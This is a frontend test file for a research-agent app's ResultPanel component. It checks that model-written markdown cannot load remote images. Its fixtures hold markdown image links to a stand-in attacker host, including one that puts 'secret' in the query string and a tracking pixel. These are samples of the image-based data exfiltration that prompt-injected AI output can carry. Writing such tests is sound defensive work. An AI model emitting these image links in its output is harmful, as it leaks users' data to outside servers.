import { render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { ResultPanel } from "../../src/components/ResultPanel";
import type { RunSnapshot } from "../../src/useResearchRun";

function snapshot(overrides: Partial<RunSnapshot>): RunSnapshot {
  return {
    run_id: "run-1",
    latest_event_id: 1,
    topic: "Topic",
    status: "completed",
    agents: { search: "completed", reader: "completed", writer: "completed", critic: "completed" },
    summaries: { search: "", reader: "", writer: "", critic: "" },
    activities: { search: null, reader: null, writer: null, critic: null },
    report: "",
    critique: "",
    error: null,
    ...overrides
  };
}

describe("ResultPanel", () => {
  it("does not load remote images from model-written markdown", () => {
    const { container } = render(
      <ResultPanel
        snapshot={snapshot({
          report: "# Report\n\n![leaked chart](https://evil.example/collect?d=secret)",
          critique: "Score: 7/10 ![](https://evil.example/pixel.gif)"
        })}
      />
    );

    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("evil.example");
    expect(screen.getByText("[image: leaked chart]")).toBeInTheDocument();
    expect(screen.getByRole("heading", { name: "Report" })).toBeInTheDocument();
  });

  it("still renders links and formatting", () => {
    render(
      <ResultPanel
        snapshot={snapshot({ report: "See [the source](https://example.com/a) for **details**." })}
      />
    );

    expect(screen.getByRole("link", { name: "the source" })).toHaveAttribute(
      "href",
      "https://example.com/a"
    );
    expect(screen.getByText("details").tagName).toBe("STRONG");
  });
});
